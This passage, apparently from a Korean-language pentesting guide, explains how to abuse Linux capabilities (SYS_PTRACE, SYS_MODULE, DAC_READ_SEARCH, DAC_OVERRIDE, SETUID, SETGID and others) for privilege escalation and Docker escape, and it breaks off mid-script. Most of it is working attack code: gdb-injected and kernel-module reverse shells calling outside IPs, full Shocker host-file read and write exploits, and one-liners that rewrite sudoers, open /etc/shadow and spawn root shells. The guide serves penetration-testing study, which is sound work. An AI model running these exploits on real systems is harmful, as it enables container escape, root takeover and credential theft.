/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**환경을 이용한 예(Docker 탈출) - 또 다른 gdb 악용**

**GDB**가 설치되어 있다면(또는 예를 들어 `apk add gdb`나 `apt install gdb`로 설치할 수 있다면), **보이는 호스트 프로세스를 디버깅**하고 해당 프로세스가 `system` 함수를 호출하도록 할 수 있습니다. 이를 위해서는 대상의 사용자 네임스페이스에서 유효한 `CAP_SYS_PTRACE`와 호스트 PID 가시성이 필요하지만, `CAP_SYS_ADMIN`은 **필요하지 않습니다** . Yama, 덤프 불가 상태, seccomp 및 LSM 정책이 여전히 연결을 차단할 수 있습니다.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

실행된 명령의 출력은 볼 수 없지만, 해당 프로세스에서 명령이 실행됩니다(따라서 리버스 셸을 얻을 수 있습니다).

> [!WARNING]
> "현재 컨텍스트에 \"system\" 기호가 없습니다." 오류가 발생하면 gdb를 통해 프로그램에 셸코드를 로드하는 이전 예제를 확인하세요.

**환경을 이용한 예제(Docker 탈출) - 셸코드 인젝션**

다음 명령을 사용해 Docker 컨테이너에서 활성화된 기능을 확인할 수 있습니다.

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

**프로세스** 목록 확인: **호스트**에서 실행 중인 프로세스 `ps -eaf`

1. **아키텍처** 확인 `uname -m`
2. 아키텍처에 맞는 **셸코드** 찾기([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. 프로세스 메모리에 **셸코드**를 **주입**할 **프로그램** 찾기([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. 프로그램의 **셸코드**를 **수정**한 다음 **컴파일**하기 `gcc inject.c -o inject`
5. **주입**하고 **셸**을 얻으세요: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 은 프로세스가 **커널 모듈을 로드 및 언로드할 수 있도록 하며(`init_module(2)`, `finit_module(2)`, `delete_module(2)` 시스템 호출),** 커널의 핵심 작업에 직접 접근할 수 있게 합니다. 이 기능은 모듈을 로드하면 커널 동작이 바뀌고 격리 경계가 무력화될 수 있어 심각한 보안 위험을 초래합니다.<sup>[[6]](#references)[[14]](#references)</sup>
일반적인 루트 권한의 Linux 컨테이너에서는 이 기능은 **공유 호스트 커널**을 대상으로 하므로 직접적인 탈출로 이어집니다. 모듈 로드는 네임스페이스로 분리되지 않으므로, 이 기능은 초기 사용자 네임스페이스에서 유효해야 합니다. gVisor, Kata, Hyper-V와 같은 사용자 공간 커널 또는 VM 격리 런타임을 사용하면 접근 가능한 커널 경계가 달라집니다. 모듈 로드는 `modules_disabled`, 커널 잠금, 서명 강제, seccomp 또는 LSM으로 차단될 수도 있습니다.<sup>[[14]](#references)</sup>

**바이너리를 이용한 예제**

다음 예제의 바이너리 **`python`** 에는 이 기능이 설정되어 있습니다.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

기본적으로 **`modprobe`** 명령은 **`/lib/modules/$(uname -r)`** 디렉터리에서 종속성 목록 및 맵 파일을 확인합니다.\
이를 악용하려면 가짜 **lib/modules** 폴더를 만듭니다.

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

그런 다음 **아래 예제 2개 중 하나의 커널 모듈을 컴파일해** 이 폴더에 복사합니다.

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

마지막으로 필요한 Python 코드를 실행해 커널 모듈을 로드합니다.

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**바이너리를 이용한 예제 2**

다음 예제의 바이너리 **`kmod`** 에는 이 기능이 설정되어 있습니다.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

즉, **`insmod`** 명령을 사용해 커널 모듈을 삽입할 수 있습니다. 아래 예시를 따라 이 권한을 악용해 **리버스 셸**을 얻어 보세요.

**환경 예시(Docker 탈출)**

다음 명령을 사용해 Docker 컨테이너에서 활성화된 기능을 확인할 수 있습니다.

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

이전 출력에서 **SYS_MODULE** 기능이 활성화된 것을 확인할 수 있습니다.<sup>[[14]](#references)</sup>

리버스 셸을 실행할 **커널 모듈**과 이를 **컴파일**할 **Makefile**을 **만듭니다** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Makefile에서 각 make 단어 앞의 공백 문자는 **스페이스가 아니라 탭이어야 합니다**!

`make`를 실행해 컴파일합니다.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

마지막으로 한 셸에서 `nc`를 시작하고, 다른 셸에서 **모듈을 로드**하면 nc 프로세스에서 셸을 받을 수 있습니다:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**이 기법의 코드는** "Abusing SYS_MODULE Capability" 실습실에서 복사했습니다 [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

이 기법의 또 다른 예시는 [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)에서 확인할 수 있습니다.

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html)를 사용하면 프로세스가 **파일 읽기 권한과 디렉터리 읽기 및 실행 권한을 우회**할 수 있습니다. 또한 `open_by_handle_at(2)` 사용을 허용합니다. 이 함수는 같은 마운트된 파일 시스템의 마운트 파일 디스크립터를 기준으로 유효한 파일 핸들을 해석합니다. 이 기능이 프로세스의 마운트 네임스페이스 밖에 있는 모든 파일을 자동으로 노출하는 것은 아닙니다. 파일 핸들을 이용해 탈출하려면 호스트와 관련된 파일 시스템 참조, 유효하거나 찾아낼 수 있는 핸들, 호환되는 파일 시스템 및 저장소 레이아웃이 필요하며, 런타임이나 LSM의 차단도 없어야 합니다. 역사적인 Docker "Shocker" 기법은 취약한 레이아웃에서 이러한 조건의 조합이 성립할 수 있음을 보여 주었습니다. 분석은 [여기](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)에서 확인할 수 있습니다.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**즉, 파일 읽기 권한 검사와 디렉터리 읽기/실행 권한 검사를 우회할 수 있습니다**.<sup>[[14]](#references)</sup>

이 기능을 가진 **사용자 지정 실행 파일**의 경우, 해당 파일이 무엇을 읽고 호출자에게 무엇을 반환하는지 살펴보세요. 호출자가 지정한 보호 대상 경로와 접두 길이를 입력으로 받아 해당 접두 부분의 전체 다이제스트를 노출하는 파일 검색 도구는 파일 읽기 오라클로 작동할 수 있습니다. 첫 `n-1`바이트를 알아낸 뒤에는 길이 `n`일 때 도구가 반환하는 다이제스트와 다음 바이트로 가능한 각 후보의 다이제스트를 비교합니다. 이는 암호학적 충돌을 찾거나 MD5를 특별히 이용하는 데 달려 있지 않습니다. 반복적으로 길이를 지정해 질의할 수 있고 결정적인 다이제스트가 표시되는 데 달려 있습니다. 접두 부분을 제어할 수 없는 전체 파일 다이제스트로는 같은 방식이 성립하지 않습니다. 호출자가 해당 도구를 실행할 수 있는지, 파일 기능이 유효해지는지, 지정한 경로에 해당 마운트 네임스페이스에서 접근할 수 있는지, 실제로 입력/출력 동작이 구현되어 있는지 확인하세요. 수동 열거 중에 이 동작을 시험하려고 알 수 없는 권한 상승 도구를 실행하지 마세요.

**바이너리 예시**

바이너리는 해당 네임스페이스에서 접근할 수 있는 파일을 읽을 수 있습니다. 따라서 `tar`와 같은 파일에 이 기능이 있으면 shadow 파일을 읽을 수 있습니다:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**binary2를 사용한 예**

이 경우 **`python`** 바이너리에 이 기능이 있다고 가정해 보겠습니다. 루트 파일을 나열하려면 다음과 같이 하면 됩니다:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

파일을 읽으려면 다음과 같이 하면 됩니다:

```python
print(open("/etc/shadow", "r").read())
```

**환경에서의 예(Docker 탈출)**

`capsh --print`를 사용하면 Docker 컨테이너에서 활성화된 기능을 확인할 수 있습니다.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

앞의 출력에서 **DAC_READ_SEARCH** 기능이 활성화된 것을 볼 수 있습니다. 이 기능은 DAC 읽기/검색 검사를 우회하고 `open_by_handle_at(2)`을 허용합니다. 단독으로는 프로세스 디버깅 기능이 아닙니다.<sup>[[14]](#references)</sup>

다음 익스플로잇의 작동 방식은 [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)에서 확인할 수 있습니다. 간단히 설명하면, **CAP_DAC_READ_SEARCH**는 권한 검사 없이 파일 시스템을 탐색하고 `open_by_handle_at(2)`을 사용할 수 있게 합니다. 관련 네임스페이스와 마운트에 접근할 수 있으면 다른 프로세스가 연 파일이 노출될 수 있습니다.<sup>[[13]](#references)[[14]](#references)</sup>

이 권한을 악용해 호스트의 파일을 읽는 원래 익스플로잇은 여기에서 찾을 수 있습니다: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); 다음은 읽을 파일을 첫 번째 인수로 지정하고 결과를 파일에 저장할 수 있도록 **수정한 버전입니다**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> 익스플로잇은 호스트에 마운트된 항목의 포인터를 찾아야 합니다. 원래 익스플로잇은 /.dockerinit 파일을 사용했고, 수정된 버전은 /etc/hostname을 사용합니다. 익스플로잇이 작동하지 않는다면 다른 파일을 지정해야 할 수 있습니다. 호스트에 마운트된 파일을 찾으려면 mount 명령을 실행하면 됩니다:

![CAP SYS MODULE - CAP DAC READ SEARCH: 익스플로잇은 호스트에 마운트된 항목의 포인터를 찾아야 합니다. 원래 익스플로잇은 /.dockerinit 파일을 사용했고, 수정된 버전은 ...을 사용합니다.](<../../images/image (407) (1).png>)

**이 기법의 코드는 "DAC_READ_SEARCH 기능 악용" 실습 자료에서** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com)를 복사했습니다.<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**이 기능은 파일 읽기 및 쓰기 권한 검사와 대부분의 실행 검사를 우회합니다**. 하지만 일반 파일을 실행하려면 실행 비트가 하나 이상 설정되어 있어야 합니다. 읽기 전용 마운트, 불변 상태 또는 LSM의 거부는 우회하지 못합니다.<sup>[[14]](#references)</sup>

권한이 있는 그룹의 구성원 자격으로 읽거나 쓸 수 있게 되는 파일을 찾아보세요. 유용한 대상은 대상 파일의 소유권과 모드 비트에 따라 달라집니다.<sup>[[14]](#references)</sup>

**바이너리를 사용한 예**

이 예에서는 vim에 이 기능이 있으므로 _passwd_, _sudoers_ 또는 _shadow_ 와 같은 파일을 수정할 수 있습니다:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**바이너리를 사용한 예 2**

이 예에서 **`python`** 바이너리에는 이 기능이 있습니다. python을 사용해 모든 파일을 덮어쓸 수 있습니다:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**환경 + CAP_DAC_READ_SEARCH 예(Docker 탈출)**

`CAP_DAC_READ_SEARCH`는 `open_by_handle_at(2)`을 허용하지만, 쓰기 권한 검사를 **우회하지는 않습니다** . 해석된 핸들을 통해 쓰려면 프로세스의 유효 파일 시스템 UID/GID 또는 ACL에 쓰기 권한이 있어야 하며, 그렇지 않으면 `CAP_DAC_OVERRIDE`가 필요합니다. 또한 호스트와 관련된 파일 시스템 참조, 지원되는 파일 핸들, 쓰기 가능한 마운트, 런타임 및 LSM 정책이 해당 작업을 허용해야 합니다. 유효 권한과 ID를 확인하세요. 어느 한 권한만으로는 호스트 대상에 쓰기 권한이 있다고 입증되지 않습니다. [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) 및 [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html)을 참조하세요.<sup>[[14]](#references)[[26]](#references)</sup>

먼저 호스트의 임의 파일을 읽기 위해 DAC_READ_SEARCH 권한을 악용하는 [**이전 섹션**](linux-capabilities.md#cap_dac_read_search)을 읽고 익스플로잇을 **컴파일**하세요.\
다음은 파일 시스템 및 쓰기 권한 조건이 앞서 충족된 경우에만 성공하는, 확인된 파일을 `O_RDWR`로 열려고 시도하는 과거 예제입니다:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

도커 컨테이너에서 탈출하려면 호스트에서 `/etc/shadow`와 `/etc/passwd` 파일을 **다운로드**하고, 여기에 **새 사용자**를 **추가**한 다음, **`shocker_write`** 를 사용해 파일을 덮어쓸 수 있습니다. 그런 다음 **ssh**로 **접속**하세요.

**이 기법의 코드는 "DAC_OVERRIDE 권한 악용" 실습실에서 복사했습니다** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**이 권한을 사용하면 프로세스가 파일의 소유권을 변경할 수 있습니다**.<sup>[[14]](#references)</sup>

**바이너리 예시**

**`python`** 바이너리에 이 권한이 있다고 가정하면, **`shadow`** 같은 파일의 소유자를 변경할 수 있습니다. 그런 다음 다른 권한이 허용하는 경우 해당 접근 권한으로 파일을 수정할 수 있습니다:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

또는 이 권한이 있는 **`ruby`** 바이너리를 사용할 수도 있습니다:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**이 권한은 권한 변경을 비롯한 여러 파일 작업에서 소유권 검사를 우회합니다**.<sup>[[14]](#references)</sup>

**바이너리 예시**

Python에 이 권한이 있으면 shadow 파일의 권한을 수정하고 **root 비밀번호를 변경**하여 권한을 상승시킬 수 있습니다:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**이 권한을 사용하면 커널이 적용하는 자격 증명 및 권한 규칙에 따라 프로세스가 유효 사용자 ID를 변경할 수 있습니다**.<sup>[[14]](#references)</sup>

**바이너리 예시**

Python에 이 **권한**이 있다면, 이를 매우 쉽게 악용해 root 권한으로 상승할 수 있습니다:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**또 다른 방법:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

유효 권한으로 `CAP_SETUID`가 설정된 **사용자 지정** 실행 파일은, 이 권한만으로 셸을 얻는다고 가정하지 말고 실행 가능한 코드 경로를 살펴보세요. 호출자가 제어하는 텍스트를 [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html)에 *형식 문자열*로 전달하면 프로세스 메모리가 노출되거나 변경될 수 있습니다. 유효한 권한 전환이 이루어지려면 취약한 호출, 제어 가능한 입력, 그리고 `setuid(0)` 이후의 후속 동작이 필요합니다. 해당 동작이 이름으로 외부 헬퍼를 실행한다면, 실행 시점의 유효 ID, 실제 `PATH`, 그리고 검색 순서상 앞선 디렉터리에 호출자가 쓰기 및 탐색 권한을 갖는지 확인하세요. 효력이 없는 파일 권한, `no_new_privs`, 고정된 신뢰 경로의 헬퍼 또는 도달할 수 없는 분기라면 결과가 달라집니다. 바이너리나 사용 가능한 소스 코드를 오프라인에서 검토하세요. 일상적인 점검 중 의심스러운 권한 상승 헬퍼를 실행하지 마세요.

## CAP_SETGID

**이 권한을 사용하면 커널이 적용하는 자격 증명 및 권한 규칙에 따라 프로세스가 유효 그룹 ID를 변경할 수 있습니다**.<sup>[[14]](#references)</sup>

권한을 상승시키기 위해 **덮어쓸 수 있는 파일이 많이 있으며,** [**여기서 아이디어를 얻을 수 있습니다**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**바이너리 예시**

이 경우 그룹을 사칭할 수 있으므로 그룹이 읽을 수 있는 흥미로운 파일을 찾아야 합니다:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

권한 상승을 위해 (읽기 또는 쓰기로) 악용할 수 있는 파일을 찾았다면, 다음과 같이 **흥미로운 그룹을 사칭하는 셸을 얻을 수 있습니다** :

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

이 경우 shadow 그룹을 사칭했으므로 `/etc/shadow` 파일을 읽을 수 있습니다:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>조합 체인: CAP_SETGID + CAP_CHOWN

두 기능을 모두 동일한 헬퍼에서 사용할 수 있을 때 실용적인 체인은 다음과 같습니다:

1. EGID를 `shadow`(또는 다른 권한 있는 그룹)로 전환합니다.
2. `/etc/shadow`에 `chown`을 사용해 그룹을 `shadow`로 유지하면서 UID를 설정합니다.
3. 대상 해시를 읽고 크랙하거나 다른 경로로 이동합니다.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

이 방법을 사용하면 직접 완전한 루트 권한을 얻을 필요가 없으며, 자격 증명 재사용을 통해 다른 곳으로 이동하기에 대개 충분합니다.

**docker**가 설치되어 있다면 **docker 그룹**을 **사칭**하고 이를 악용해 [**docker 소켓**과 통신하여 권한을 상승시킬 수](#writable-docker-socket) 있습니다.

## CAP_SETFCAP

**이 기능을 사용하면 프로세스가 파일 기능을 설정할 수 있습니다**.<sup>[[14]](#references)</sup>

**바이너리 예시**

python에 이 **기능**이 있다면 이를 매우 쉽게 악용해 루트 권한으로 상승할 수 있습니다:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
